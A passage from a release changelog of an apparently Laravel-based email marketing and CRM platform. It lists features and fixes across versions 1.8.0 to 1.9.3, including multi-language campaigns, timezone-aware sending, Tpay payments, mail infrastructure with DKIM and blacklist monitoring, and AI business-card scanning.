  - Added `init: true` to all PHP containers (`app`, `scheduler`, `queue`, `reverb`) in both `docker-compose.yml` and `docker-compose.dev.yml`.
  - Fixes zombie processes accumulating in the `scheduler` container (~5760/day) caused by `runInBackground()` tasks forking child PHP processes every minute without an init process (PID 1) to reap them.
  - Docker now injects Tini as PID 1, which properly calls `wait()` on terminated child processes.

### Changed

- **Queue Diagnostic Logging:**
  - Added `Log::debug()` calls to `CronScheduleService::processQueue()` for two previously silent skip conditions: list schedule disallowed and list volume limit reached. Logs include entry ID, list ID, message ID, and relevant context to help diagnose why entries remain in `planned` status.

## [1.9.3] – Short Description

**Release date:** 2026-02-15

### Added

- **Multi-Language Campaign System:**
  - **Database:** Added `language` column to `subscribers` table. Created `message_translations` table for storing per-language message content (subject, preheader, content).
  - **Subscriber Language Preference:** Subscribers can now have a preferred language set via Create/Edit forms, public preferences page, and CSV import.
  - **Message Translations UI:** Full translation management in Message Create with language tabs, add/remove translations, copy from default, and per-language subject/preheader/content editing.
  - **Language-Aware Sending:** `SendEmailJob` resolves language-specific content before sending, with fallback to default language.
  - **Subscriber List:** Added sortable "Language" column to the subscriber table (hidden by default) with globe badge display.
  - **CSV Import:** Added `language` field to import column mapping with auto-detection for headers (`language`, `lang`, `język`, `locale`).
  - **Public Preferences:** Added language selector to the public subscriber preferences page (`preferences.blade.php`).
  - **API:** Updated `SubscriberResource` to include the `language` field.
  - **i18n:** Replaced hardcoded Polish labels with `$t()` calls in Create, Edit, and Overview forms.
  - **Localization:** Full translations for all language features in PL, EN, DE, ES.

- **CRM Auto-Convert Setting:**
  - Added user-configurable toggle "Auto-convert warm contacts" in **CRM → Scoring Rules** settings.
  - When enabled (default), subscribers from mailing lists are automatically converted to CRM contacts when automation scoring or deal creation rules are triggered.
  - When disabled, scoring and deal actions will skip auto-creation — contacts must be added to CRM explicitly.
  - Setting is stored in `User.settings` JSON column under `crm.auto_convert_contacts`.
  - Backend: Modified `addScore()` and `createCrmDeal()` in `AutomationActionExecutor.php` to respect the setting.
  - Frontend: Toggle card with icon and description in `ScoringRules.vue`.
  - Route: `POST /crm/scoring/toggle-auto-convert` handled by `LeadScoringController::toggleAutoConvert()`.
  - Localization: Full translations in PL, EN, DE, ES.

- **Timezone-Aware Email Sending:**
  - **Database:** Added `timezone` column to `subscribers` table. Added `send_in_subscriber_timezone` boolean column to `messages` table.
  - **Subscriber Timezone:** Subscribers can now have an individual timezone. Added `getEffectiveTimezone()` helper on `Subscriber` model with configurable fallback.
  - **Per-Subscriber Scheduling:** When "Send in subscriber's timezone" is enabled, autoresponder `time_of_day` and broadcast `scheduled_at` are interpreted in each subscriber's local timezone, with per-subscriber UTC conversion in `CronScheduleService`.
  - **Fallback Logic:** Subscribers without a timezone fall back to the message's effective timezone hierarchy (Message → List → Group → User Account).
  - **Frontend:** Added checkbox in Message Create/Edit (Settings tab, below timezone selector), conditionally visible when `time_of_day` is set or scheduled send is selected.
  - **Controller:** Updated `MessageController` store/update validation and edit data exposure for the new flag.
  - **Localization:** Full translations in PL, EN, DE, ES.
  - **Tests:** Added `CronScheduleServiceTimezoneTest` with 6 test cases covering per-subscriber timezone gating, UTC fallback, and helper method behavior.

### Fixed

- **Message Statistics:**
  - **Queue Stats Display:** Fixed an issue where message statistics (sent, planned, failed) for autoresponder messages were showing as zero in the main list view.
  - **Detailed Status:** Added detailed breakdown of queue status (Sent, Planned, Queued, Failed, Skipped) directly in the message list for autoresponders.
  - **Localization:** Added missing translation keys for queue statistics in PL, EN, DE, ES.

### Changed

## [1.9.2] – Short Description

**Release date:** 2026-02-07

### Added

- **Tpay Integration (Polish Payments):**
  - **Full Gateway Integration:** Implemented complete support for Tpay payment processor including bank transfers, BLIK, and credit cards.
  - **Marketplace Page:** Added dedicated Tpay integration page (`/marketplace/tpay`) with features overview and setup guide.
  - **Product Management:** New "Tpay Products" section (`/settings/tpay-products`) for creating and managing payment links.
  - **Sales Funnels:** Tpay products fully integrated into Sales Funnels system (post-purchase actions, tagging, list subscription).
  - **Secure Checkout:** Redirect-based checkout flow with automatic return handling and status verification.
  - **Webhook System:** Robust webhook handling with JWS signature verification for real-time transaction updates.
  - **Configuration:** Settings page for API credentials (Client ID, Secret, Security Code) with Sandbox mode support.
  - **Localization:** Complete translations for all Tpay interfaces in PL, EN, DE, ES.

### Fixed

- **Deliverability - SPF Configuration:**
  - Fixed incorrect hardcoded `include:netsendo` SPF mechanism by replacing it with dynamic installation domain (e.g., `include:_spf.yourdomain.com`).
  - Fixed SPF record generation to correctly aggregate providers from all mailboxes sharing the same domain (e.g., merging SendGrid and NMI includes).
  - Fixed NMI provider configuration to use correct dynamic SPF include path based on the application URL.

### Changed

## [1.9.1] – Short Description

**Release date:** 2026-02-04

### Changed

- **CardIntel Mobile Optimization:**
  - **Responsive Layouts:** Complete mobile optimization for Dashboard, Queue, Memory, Settings, and Show pages.
  - **Queue Card View:** Replaced large data table with a touch-friendly Card List view on mobile devices for better readability.
  - **Navigation:** Implemented scrollable tab navigation and stacked headers for improved mobile usability.
  - **Adaptive Grids:** Dashboard statistics and settings forms now automatically adjust from multi-column to single-column layouts on smaller screens.

- **Message List Sorting:**
  - Changed default sorting logic for Email and SMS lists.
  - Broadcasts (sent/scheduled) are now sorted by effective sending date (`scheduled_at` or `sent_at`) instead of creation date.
  - Drafts and Autoresponders continue to be sorted by creation date.
- **Message List UI:**
  - Added display of sending date under "Sent" status for Email and SMS lists.
  - Added display of scheduled date under "Scheduled" status for SMS lists.

### Fixed

- **Campaign Architect:**
  - Fixed a critical bug where revenue projections were massively inflated due to a hardcoded fallback of 1000 subscribers instead of using the actual audience size. This caused forecasts like $350,000 when sending to only 11 people.
- **Message Machine:**
  - Fixed an issue where duplicatiing a message did not copy the tracked links configuration (`MessageTrackedLink` records), causing the copy to lose all link tracking settings.
- **CardIntel Agent:**
  - Fixed 422 upload error when uploading photos from mobile devices (camera or gallery). Extended MIME type validation to accept `image/jpg` and `application/octet-stream` with extension-based fallback verification for iOS/Android compatibility.

## [1.9.0] – Short Description

**Release date:** 2026-02-03

### Added

- **NMI (NetSendo Mail Infrastructure) - Complete Feature Set:**
  - **Core Backend:**
    - Created `IpPool` and `DedicatedIpAddress` models for managing sending infrastructure (Shared/Dedicated).
    - Implemented `IpWarmingService` with intelligent 28-day warming schedule and automated daily limit enforcement.
    - Implemented `DkimKeyManager` for generating 2048-bit RSA keys, managing selectors, and validating DNS records.
    - Implemented `BlacklistMonitorService` for real-time IP reputation checking against major DNSBLs (Zen, SpamCop, etc.).
    - Updated `DomainConfiguration` to support direct assignment of dedicated IPs.
  - **Frontend - Management Dashboard:**
    - **Dashboard:** New NMI Dashboard (`/settings/nmi`) with real-time health metrics, IP pool management, and dedicated IP inventory.
    - **IP Detail View:** Comprehensive IP management page (`/settings/nmi/ips/{ip}`) displaying warming progress, daily limits, and sending stats.
    - **Warming Controls:** UI controls for initiating/pausing IP warming and visualizing progress/schedule.
    - **DKIM Management:** Built-in tools for generating, rotating, and verifying DKIM keys with "One-Click Copy" DNS records.
    - **Blacklist Monitor:** On-demand and scheduled blacklist status checking with visual status indicators.
  - **Infrastructure (Docker/Haraka):**
    - Integrated **Haraka MTA** (Mail Transfer Agent) as a dedicated container (`nmi-mta`) for high-performance email delivery.
    - Added NMI service to `docker-compose.yml` (Production) and `docker-compose.dev.yml` (Development).
    - Configured persistent volumes for NMI queues, logs, DKIM keys, and TLS certificates.
  - **Localization:**
    - Complete, native-quality translations for all NMI interfaces in **Polish, English, German, and Spanish**.

### Fixed

- **NMI Localization:**
  - Fixed missing translations for NMI Pool Detail page in all supported languages.
  - Resolved `dedicated_ips` key conflict in Polish locale.

### Documentation

- **NMI Documentation:**
  - Added `docs/NMI.md` with complete user guide, configuration reference, and migration instructions.
  - Updated `.env.example` with all NMI environment variables.
  - Added NMI feature mention in `README.md`.

## [1.8.8] – Short Description

**Release date:** 2026-02-02

### Added

- **Deliverability Shield Generators:**
  - **DMARC One-Click Generator:** Implemented a new tool to automatically generate optimal DMARC records with configurable policies (None/Quarantine/Reject) and reporting addresses.
  - **SPF Auto-Fix:** Implemented an intelligent SPF generator that detects email providers, validates lookup limits, and suggests optimized records with "One-Click Fix" capability.
  - **Smart Upgrade Paths:** Added logic to guide users safely from "Quarantine" to "Reject" policies for DMARC.
  - **Localization:** Added comprehensive translations for all generator features in PL, EN, DE, ES.

- **System Messages Improvements:**
  - **Fixed Ordering:** Implemented a fixed, logical order for system emails (Signup → Activation → Welcome → Resubscribe → Management → Unsubscribe → Admin) to ensure consistency across all lists.
  - **UI Descriptions:** Added descriptive helper text for each system email in both desktop (table view) and mobile (card view) interfaces.
  - **Localization:** Added full descriptions for all 12 system emails in PL, EN, DE, ES.

- **System Pages Improvements:**
  - **Fixed Ordering:** Implemented a fixed, logical order for system pages (Signup → Activation → Unsubscribe) to ensure consistency across all lists.
  - **UI Descriptions:** Added descriptive helper text for each system page in the table view.
  - **Localization:** Added full descriptions for all 8 system pages in PL, EN, DE, ES.

- **Deliverability Shield:**
  - Implemented **Provider-Aware DNS Verification** for improved accuracy.
  - Added specific SPF checks for **SendGrid** (`sendgrid.net`) and **Gmail** (`_spf.google.com`).
  - Added support for checking multiple DKIM selectors based on the provider (e.g., `s1`, `s2`, `sendgrid` for SendGrid).
  - Added detailed error messages identifying exactly which required includes or selectors are missing.
  - Added translations for provider-specific DNS issues in PL, EN, DE, ES.

- **CardIntel Agent:**
  - Added **Desktop Camera Support** for MacBooks and USB webcams using MediaDevices API.
  - Added automatic camera detection to dynamically show/hide the "Take Photo" button based on hardware availability.
  - Added support for **HEIC/HEIF** business card images from mobile devices.

### Fixed

- **CardIntel Agent:**
  - Fixed photo upload failure on mobile devices by switching from extension-based to proper MIME type validation.
  - Fixed missing file extensions for mobile camera photos by implementing a MIME-based fallback.
  - Added missing `image/heif` MIME type to the storage service allowed list.

- **Translation System:**
  - Fixed a critical issue where frontend translations (Vue i18n) for Deliverability features were missing from JSON locale files, causing raw keys to be displayed.
  - Synchronized translation keys between backend (PHP) and frontend (JSON) files for PL, EN, DE, and ES.

- **Subscriber Management:**
  - Fixed `Call to a member function contains() on null` error by adding safe null checks for `tags` relationship in `addTag`, `removeTag`, and `syncTagsWithEvents` methods.

- **Message Statistics:**
  - Fixed "Select All" functionality in "Recent Opens" and "Recent Clicks" sections to correctly add all visible items to selection instead of toggling them off when already selected.
  - Improved "Select All" to fetch ALL subscriber IDs matching the current filter (across all pages), not just the current page.
  - Added total counts display in section headers for "Recent Opens" and "Recent Clicks" (e.g., "Ostatnie Otwarcia (125)").
  - Added loading state feedback to "Select All" buttons during AJAX requests.

- **System Message Preview:**
  - Fixed link navigation in system message preview by allowing popups and top navigation in the iframe sandbox.

- **Automation System:**
  - Fixed `Data truncated` error by adding missing `status_changed` value to `crm_activities` type ENUM.
  - Fixed `add_tag` action failure by adding support for `tag` key in configuration payload.

- **CRM Lead Scoring:**
  - Fixed `TypeError` in `LeadScoreHistory` when logging score updates for contacts with null initial score.

## [1.8.7] – Short Description

**Release date:** 2026-02-02

### Added

- **DMARC Wizard:**
  - Added "Copy to clipboard" buttons for Host and Target fields in the DNS setup step for better UX.

- **Deliverability Shield:**
  - Added localhost environment detection for Domain Verification.
  - Added warning banners in DmarcWiz and DomainStatus when running on localhost (DNS verification disabled).

- **InboxPassport AI - Message Editor Integration:**
  - Added "Check Deliverability" button to the message editor (next to Test button).
  - Quick content analysis available directly while composing messages.
  - Displays Inbox Score, Predicted Folder (Inbox/Promotions/Spam), issues, and recommendations in a modal.
  - Works in two modes: full simulation (with verified domain) and content-only analysis (without domain).
  - Full translations in PL, EN, DE, ES.

- **Statistics Bulk Actions:**
  - **Bulk Selection:** Added checkboxes to "Recent Opens" and "Recent Clicks" tables on the message statistics page, allowing multi-selection of subscribers.
  - **Bulk Action Bar:** Implemented a contextual action bar that appears when items are selected, offering "Add to List" and "Deselect All" options.
  - **Bulk Add to List:** Added `BulkAddToListModal` component for adding multiple selected subscribers to a mailing list at once.
  - **Localization:** Full translations for bulk operations in PL, EN, DE, ES.

- **CardIntel Personalization:**
  - **Message Personalization:** Added options for Formality (Formal/Informal) and Gender (Auto/Male/Female) to customize message generation.
  - **Smart Gender Detection:** Implemented automatic gender detection from Polish first names for correct grammatical inflection.
  - **Enhanced AI Prompts:** Updated decision engine to generate grammatically correct Polish forms based on selected gender and formality.
  - **Add to List:** Added full support for adding scanned contacts directly to mailing lists via a new modal.
  - **Localization:** Added translations for all new personalization UI elements in PL, EN, DE.

### Fixed

- **CardIntel Actions:**
  - Fixed "Send Email" button not functioning (missing event handler).
  - Fixed "Add to List" button not functioning and implemented missing list selection modal.

- **DMARC Verification:**
  - Fixed CNAME verification target to dynamically use the installation's domain (from `APP_URL`) instead of a hardcoded value, ensuring correct verification for white-label installations.

- **Domain Management:**
  - Fixed `UniqueConstraintViolationException` when re-adding a previously deleted domain by changing soft deletes to force deletes for `DomainConfiguration`.
  - Fixed domain validation logic to normalize domains to lowercase before uniqueness check.

### Changed

- **DMARC Wizard:**
  - Simplified domain addition flow to a single step (removed redundant preview step).
  - Improved "Continue" button label to "Add Domain" for clarity.

## [1.8.6] – Short Description

**Release date:** 2026-02-02

### Added

- **Deliverability Shield:**
  - **Dashboard:** New comprehensive dashboard (`/deliverability`) for monitoring domain health and inbox placement.
  - **DMARC Wiz:** Step-by-step wizard for adding and verifying sending domains with automatic CNAME generation.
  - **InboxPassport AI:** AI-powered simulation tool that predicts inbox placement (Primary/Promotions/Spam) before sending.
    - Analyzes content for spam triggers, link reputation, and HTML/formatting issues.
    - Provides detailed recommendations and confidence scores.
  - **Domain Monitoring:** Continuous checking of DNS records (SPF, DKIM, DMARC) with historical tracking.
  - **Alerts System:** Automated notifications for critical deliverability issues (e.g., DMARC policy changes, DNS failures).
  - **Scheduler Integration:** New cron jobs (`deliverability:check-domains`, `deliverability:upgrade-dmarc`) for background monitoring.
  - **Sidebar Integration:** Added "Deliverability Shield" link to Settings group (visible to all users).
  - **License Integration:** GOLD users get full access; SILVER users see feature preview and upgrade options.
  - **Localization:** Full translations for all features in PL, EN, DE.

### Fixed

### Changed

- **CardIntel Token Limits:**
  - Increased token limits for AI operations to prevent truncation on large inputs:
    - OCR Extraction: 1500 -> 4000 tokens
    - Message Generation: 800 -> 4000 tokens
    - Website Summary: 300 -> 1000 tokens
    - AI Analysis: 200 -> 800 tokens

## [1.8.5] – Short Description

**Release date:** 2026-02-02

### Added

- **CardIntel File Upload:**
  - **Multi-file Support:** Added ability to upload multiple business cards at once with batch processing.
  - **Upload Mode Selection:** Users can choose between "Single File" (immediate processing) and "Multiple Files" (queue batch processing) modes.
  - **Drag & Drop:** Implemented drag-and-drop file upload for better UX.
  - **File Management:** Added file list with individual file removal and "Clear All" functionality for batch mode.
  - **Progress Tracking:** Visual upload progress bar with percentage indicator.
  - **User Instructions:** Added helpful tips section explaining both upload modes and supported formats.
  - **Localization:** Full translations for file upload functionality in PL, EN, DE, ES.

- **CardIntel Enhancements:**
  - **HTML Formatting:** Added ability for AI to generate HTML formatted emails with configurable allowed tags (`allowed_html_tags`).
  - **Structure:** AI messages now include a subject and preheader for better inbox presentation.
  - **Email Sending:** Implemented full email sending flow integrated with CRM.
    - Automatically creates or links a CRM Contact for the recipient.
    - Logs the "Email Sent" activity in the contact's history.
    - Uses the configured Default Mailbox or system default.
  - **Custom AI Prompt:** Added setting to provide custom instructions to the AI generation engine.
  - **Localization:** Full translations for new settings and features in PL, EN, DE, ES.

- **System Messages & Pages UX:**
  - **Context Label:** Added "Show for:" label above the list selector to clarify context switching.
  - **Helper Text:** Added hint text "Select a list to edit only for that list" to the dropdown trigger.
  - **Info Box:** Added informational box explaining the hierarchy between global defaults and list-specific templates.
  - **Consistency:** Applied consistent UX pattern to both "System Emails" and "System Pages" sections.
  - **Localization:** Added new UX translation keys to PL, EN, DE, ES.

### Fixed

- **CardIntel Controller:**
  - Fixed access to protected property `$decisionEngine` by implementing a public `getRecommendations` accessor in `CardIntelService`.

- **CardIntel Mode Switching:**
  - Fixed non-functional mode selection buttons (Manual, Agent, Auto) in the Scan tab.
  - Mode changes now persist to backend settings immediately via AJAX.
  - Header badge updates in real-time when switching modes (no page refresh needed).
  - Added mode descriptions under each button for better UX clarity.
  - UI now consistent with the Settings tab mode selection pattern.

- **CardIntel Settings JSON Response:**
  - Fixed Inertia JSON error when saving settings (was returning plain JSON instead of redirect).
  - Backend now correctly distinguishes between pure AJAX and Inertia requests.

- **CardIntel Translations:**
  - Fixed missing Polish translations for CRM sync mode descriptions.
  - Added `navigation.api_keys` translation to all languages (PL, EN, DE, ES).

### Changed

## [1.8.4] – Short Description

**Release date:** 2026-02-01

### Added

- **Campaign Auditor - User Currency Support:**
  - Revenue loss amounts are now displayed in the user's preferred currency (from Profile settings) instead of hardcoded USD.
  - Added automatic currency conversion using NBP exchange rates via `CurrencyExchangeService`.
  - If no currency is set in user profile, defaults to USD for backward compatibility.

- **Copy List Feature:**
  - **Email Lists:** Added ability to copy mailing lists with customizable options.
  - **SMS Lists:** Added ability to copy SMS lists with customizable options.
  - **Copy Options:**
    - Copy subscribers (optional)
    - Copy system messages and pages (email lists only)
    - Set custom name for the new list
    - Set visibility (public/private) for the new list
  - **Preserved Data:** Group assignment, tags, and list settings are always copied.
  - **UI:** New `CopyListModal.vue` components for both list types, integrated into grid and table views.
  - **Backend:** New `copy` method in `MailingListController` and `SmsListController` with dedicated routes.
  - **Localization:** Full translations in PL, EN, DE, ES.

- **CardIntel AI Vision Integration:**
  - **Vision Providers:** Added `supportsVision()` and `generateWithImage()` methods to `OpenAiProvider` and `GeminiProvider` for image-based AI analysis.
  - **Settings Status:** CardIntel settings page now displays AI Vision provider status with visual indicators (green/red) showing which providers are configured and active.
  - **Provider Detection:** Backend automatically detects vision-capable providers (OpenAI GPT-4o, Google Gemini) and their integration status.
  - **UI Feedback:** Added direct link to AI settings when no vision provider is configured.
  - **Localization:** Full CardIntel translations added for Spanish (ES) and German (DE), including all dashboard, settings, queue, memory, and vision status strings.

### Fixed

### Changed

## [1.8.3] – Short Description

**Release date:** 2026-02-01

### Added

- **Message Statistics - Add to List:**
  - Added "Actions" column to "Recent Opens" and "Recent Clicks" tables on the message statistics page.
  - New `AddToListDropdown` component allowing quick subscriber addition to mailing lists directly from statistics view.
  - Dropdown features searchable list selection and success/error feedback.
  - Backend extended to support URL search in "Recent Clicks" table and include `subscriber_id` in response.
  - Full translations in PL, EN, DE, ES.

### Fixed

### Changed

## [1.8.2] – Short Description

**Release date:** 2026-01-31

### Added

- **CRM Lead Quick Action:**
  - **Quick Add to CRM:** Added "Add to CRM" quick action button in the subscribers list (`subscribers.index`).
  - **Status Indicator:** Implemented visual feedback using a green icon for subscribers who are already CRM contacts.
  - **Duplicate Prevention:** Clicking the action for an existing contact shows a warning toast instead of creating a duplicate.
  - **Backend Logic:** Added `addToCrm` endpoint in `SubscriberController` to create a new CRM lead from subscriber data.
  - **UX:** Added toast notifications for successful addition or error states.
  - **Localization:** Full translations for the new action in PL and EN.

- **CRM Contact Selection for Email:**
  - **Direct CRM Targeting:** Added ability to select individual CRM contacts as recipients for broadcast messages, independent of email lists.
  - **Exclusions:** Implemented ability to specifically exclude individual CRM contacts from a campaign.
  - **CRM Contact Selector:** New Vue component with real-time search, status badges, and multi-selection support.
  - **Backend Integration:** Updated `MessageController` to handle `crm_contact_ids` and `excluded_crm_contact_ids`, including proper unique recipient calculation.
  - **API:** Added `searchCrmContacts` endpoint with support for searching by email, name, phone, and company.
  - **Localization:** Full translations for all CRM contact selection features in PL, EN, DE, ES.

### Fixed

- **CRM Contact Integration:**
  - **Search Fix:** Fixed 500 error in `searchCrmContacts` by correctly joining `subscribers` table to search by email/name/phone.
  - **UI Styling:** Fixed dark mode visibility issues in CRM contact selector badges.
  - **Validation:** Updated message validation to allow sending broadcasts with only CRM contacts (no list required).

### Fixed

- **Default Automations Not Loading on Production:**
  - Fixed issue where default AutoTag Pro automations were not automatically seeded on existing installations.
  - Added `php artisan automations:seed-defaults` to `docker-entrypoint.sh` startup script, ensuring default automations are seeded for all users on every container restart.
  - Added `DefaultAutomationsSeeder` to `DatabaseSeeder` for new installations via `php artisan db:seed`.
  - The seeder is idempotent (safe to run multiple times) - it skips users who already have system automations.

- **Lead Scoring Not Working (Score = 0 for all contacts):**
  - Fixed issue where Lead Scoring rules were only seeded when a user visited the Lead Scoring settings page, causing all contacts to have a score of 0.
  - Added auto-seeding of default Lead Scoring rules in `User` model when new admin users are created.
  - Created `php artisan netsendo:seed-lead-scoring-rules` command to seed rules for existing users without any rules.
  - Added Lead Scoring rules seeding to `docker-entrypoint.sh` startup script, ensuring all containers automatically seed rules on startup.
  - The seeder is idempotent (safe to run multiple times) - it only creates rules for users who don't have any.

- **Automation Restore Defaults - 500 Error:**
  - Fixed 500 error when clicking "Restore Defaults" button on Automations page.
  - Added missing trigger events to database ENUM: `crm_deal_created`, `crm_contact_status_changed`, `crm_score_threshold`, `crm_activity_logged`.
  - Changed restore logic to ADD missing default automations instead of deleting and recreating all system automations.
  - Default automations are now set to ACTIVE immediately upon creation (previously inactive).
  - Existing user automations (both custom and system) are preserved when restoring defaults.

## [1.8.1] – Short Description

**Release date:** 2026-01-31

### Added

- **AI Integration:**
  - Added support for **MoonshotAI Kimi K2.5** model via OpenRouter (`moonshotai/kimi-k2.5`) in all AI assistants.
  - Updated AI settings to include the new model in the selection list.
  - Improved model fetching to prioritize popular models even if not yet returned by API.
  - Added support for **Kimi K2.5** model in Ollama (`kimi-k2.5:cloud`) integration.
  - Added Optional API Key support for Ollama provider (allowing connection to secured/proxied Ollama instances).

- **AutoTag Pro - Behavioral Segmentation Engine:**
  - **Automations System:** Complete rule-based automation engine with visual builder for creating subscriber tagging and scoring rules.
  - **Trigger Events:** Support for 30+ trigger types including email opens/clicks, form submissions, purchases, pixel tracking (cart abandonment, product views), CRM events (deal stage changes, task completion), and subscriber lifecycle events.
  - **Actions:** Automated actions include adding/removing tags, adjusting lead scores, subscribing to lists, sending notifications, and creating CRM tasks.
  - **Condition Builder:** Advanced condition logic (AND/OR) for filtering which subscribers trigger automations.
  - **Execution Logging:** Full audit trail with `AutomationRuleLog` tracking trigger events, actions executed, and success/failure status.
  - **Segmentation Dashboard:** New `/segmentation` page with real-time analytics:
    - Tag distribution chart showing top 15 tags by subscriber count.
    - Score-based segments (Cold, Warm, Hot, Super Hot) with CRM contact counts.
    - Automation statistics: total rules, active rules, executions (24h/7d), success rate.
    - Top triggers breakdown showing most active automation triggers.
    - Recent activity feed with last 10 automation executions.
    - 7-day engagement trend chart showing daily execution volume.
  - **UI Components:** `Automations/Index.vue` for rule management, `Automations/Builder.vue` for visual rule creation.
  - **Sidebar Integration:** Added Segmentation Dashboard link to sidebar under automation group.
  - **Database:** `AutomationRule` and `AutomationRuleLog` models with full relationship support.
  - Full translations in PL, EN, DE, ES.

- **Default Automations System:**
  - Added 6 pre-configured automation templates that are seeded for each user on fresh install.
  - Templates include: Cold Lead Detection, Engaged Reader, Purchase Behavior, Click Champion, Welcome Sequence Trigger, and Cart Abandonment.
  - Added `is_system` and `system_key` columns to `automation_rules` table for identifying default automations.
  - Created `DefaultAutomationsSeeder` with factory templates and restore functionality.
  - Created `php artisan automations:seed-defaults` command for manual seeding.
  - Added "Restore Defaults" button to Automations page header with confirmation modal.
  - Added "Default" badge displayed next to system automation names in the list.
  - Expanded `trigger_event` ENUM to support all modern triggers including `subscriber_inactive`, `purchase`, `pixel_cart_abandoned`, and CRM events.
  - Full translations for restore functionality in PL, EN, DE, ES.

### Improved

- **A/B Testing Distribution:**
  - Implemented balanced round-robin style distribution for variant assignment instead of pure random selection.
  - Ensures accurate 50/50 split even for small sample sizes (e.g., 2 recipients), preventing scenarios where all recipients are assigned to a single variant.

- **A/B Testing Results - Sample Period Statistics:**
  - A/B test results now show only statistics from the test period (sample), excluding winner rollout to remaining audience.
  - All variant metrics (sent, opens, clicks, rates) are filtered to only include data before `test_ended_at`.
  - Added `getTotalMetrics()` method for accessing complete statistics including post-test winner sends.

- **Calendly Integration Settings UI:**
  - **Enhanced List Selection:** Replaced standard multi-select inputs with searchable checkbox lists for "Mailing Lists" and "Tags" in the settings modal.
  - **Better UX:** Added search functionality to easily find specific lists/tags in large collections.
  - **Dark Mode Support:** Fixed text visibility issues on dark backgrounds for list items.
  - **Clear Feedback:** Added "No results found" states and selected item counters.
  - **Per Event Type Configuration:** Added ability to configure different mailing lists and tags for each Calendly event type independently.

### Fixed

- **AI Model Selection:**
  - Fixed an issue where newly added default models (like MoonshotAI Kimi K2.5) were not visible in assistant dropdowns for existing integrations.
  - Updated `ActiveAiModelsController` to always merge default models with stored integration models.

- **Email Sending - Mailbox Configuration:**
  - Fixed an issue where emails were marked as "sent" even when no mailbox was configured (default mailer fallback removed).
  - System now throws a clear exception when trying to send without a valid mailbox, ensuring failed sends are properly tracked.

- **Calendly Integration - Webhook Subscription:**
  - Fixed "Invalid Argument" error when creating webhook subscription.
  - Corrected event name from `invitee.no_show` to `invitee_no_show.created` per Calendly API specs.

- **Calendly Integration - Inertia Response Errors:**
  - Fixed "plain JSON response was received" errors for Sync Event Types, Test Webhook, and Update Settings actions.
  - Changed controller methods to return proper Inertia-compatible redirect responses.

- **Calendly Integration - OAuth Connect Route:**
  - Fixed "405 Method Not Allowed" error when connecting Calendly account.
  - Changed `/settings/calendly/connect` route from GET to POST to match frontend form submission.

- **Calendly Integration - Migration Safety:**
  - Fixed "Table already exists" error (`SQLSTATE[42S01]`) when running migrations on servers with existing `calendly_integrations` table.
  - Added `Schema::hasTable()` check to prevent duplicate table creation.

- **Calendly Integration - OAuth Token Storage:**
  - Fixed "Column 'access_token' cannot be null" error (`SQLSTATE[23000]`) during OAuth connection flow.
  - Made `access_token` and `refresh_token` columns nullable to support two-phase OAuth (credentials saved first, tokens obtained after callback).

## [1.8.0] – Short Description

**Release date:** 2026-01-30

### Added

- **Calendly Integration:**
  - **Full OAuth 2.0 Integration:** Implemented complete Calendly integration with secure OAuth flow for connecting user accounts.
  - **Per-User API Credentials:** Users can now enter their own Calendly Client ID and Client Secret directly in the UI, eliminating the need for `.env` configuration.
  - **Encrypted Credential Storage:** API credentials are encrypted at rest using Laravel's Crypt facade for security.
  - **Webhook Support:** Automatic webhook registration for real-time sync of booking events (`invitee.created`, `invitee.canceled`, `invitee.no_show`).
  - **CRM Integration:** Bookings automatically create CRM contacts and tasks based on configurable settings.
  - **Mailing List Integration:** Invitees can be automatically added to selected mailing lists with optional tags.
  - **Event Type Sync:** Pulls and displays available Calendly event types from connected accounts.
  - **Marketplace Entry:** Added Calendly to the Marketplace active integrations list.
  - **Database:** New `calendly_integrations` table with encrypted token and credential storage.
  - **UI Components:** Connect modal with API credential input, settings modal for CRM/mailing list configuration.

- **Mailing List UX:**
  - **Toast Notifications:** Implemented toast notification system in Mailing List Edit form to display success/error messages.
  - **Feedback:** Added visual feedback for save actions with `onSuccess` and `onError` handling.
- **CRM Contact Editing:**
  - **Edit Modal:** Implemented a dedicated modal for editing contact details, including name, phone, status, score, position, source, company, and owner.
  - **Quick Edit:** Added an "Edit" button (pencil icon) to the contact list view (`Index.vue`) for quick access.
  - **Detailed Edit:** Added an "Edit" button to the contact details page (`Show.vue`) header.
  - **Localization:** Full translations for all edit functionality in PL, EN, DE, ES.

- **CRM Task Deletion:**
  - **Delete Action:** Added "Delete" button to the Task Modal (visible only in edit mode) allowing users to remove tasks directly from the details view.
  - **Safety Mechanism:** Implemented a confirmation modal with "danger" styling to prevent accidental deletions.
  - **Real-time Updates:** Task list and related views (Contact Profile) now automatically refresh upon task deletion.
  - **Localization:** Added translations for all delete actions and confirmation messages in PL, EN, DE, ES.

- **Message Validation Feedback:**
  - **Frontend Validation:** Added client-side validation in message creation/editing form (`Create.vue`) that checks for required fields (subject, recipient lists) before submitting.
  - **Toast Notifications:** Implemented toast notification system to display clear validation error messages when save fails.
  - **Automatic Tab Switching:** When validation errors occur, the form automatically navigates to the tab containing the field with the error.
  - **Backend Error Handling:** Added `onError` callback to form submission to catch and display server-side validation errors.
  - **Localization:** Full translations in PL, EN, DE, ES for validation messages (`messages.validation.*`).

### Improved

- **Message List Performance:**
  - **Progressive Loading:** Implemented progressive loading for recipient counts and skipped counts in the message list view.
  - **N+1 Logic:** Replaced blocking N+1 queries with a batched asynchronous loading strategy.
  - **Optimization:** First 5 messages load stats immediately, subsequent messages load in background batches of 5 every 2 seconds, reducing initial load time from seconds to milliseconds.
  - **Backend:** Added new `/messages/recipient-counts` endpoint for efficient batch stat retrieval in `MessageController`.

### Fixed

- **Calendly Integration - Team Members Query:**
  - Fixed `Unknown column 'parent_id'` SQL error in CalendlyController by using the correct `teamMembers()` relationship with `admin_user_id` column.

- **Mailing List Saving:**
  - **Redirect Issue:** Fixed `update` action redirecting to index instead of back, causing flash messages to be lost and confusing UX. Now resolves to `back()`.
  - **Tags Validation:** Fixed strict `exists` validation for tags failing on production because it didn't account for user scope. Now validates tags against the authenticated user's available tags.
  - **Frontend Mapping:** Fixed tags mapping in `Edit.vue` to correctly handle both array of IDs and array of objects, preventing data loss during save.
  - **Scroll Position:** Added `preserveScroll: true` to form submission to maintain user context after save.
- **Lead Scoring - Queue Connection Mismatch:**
  - Fixed `LeadScoringListener` using hardcoded `database` queue connection while the queue worker processes `redis` (from `QUEUE_CONNECTION` in `.env`).
  - Scoring jobs were accumulating in the `jobs` table instead of being processed.
  - Removed explicit `$connection = 'database'` to use the default queue connection.
  - **Action Required:** After deployment, clear stuck jobs with `php artisan tinker --execute="DB::table('jobs')->truncate();"` or process them with `php artisan queue:work database --queue=default --stop-when-empty`.

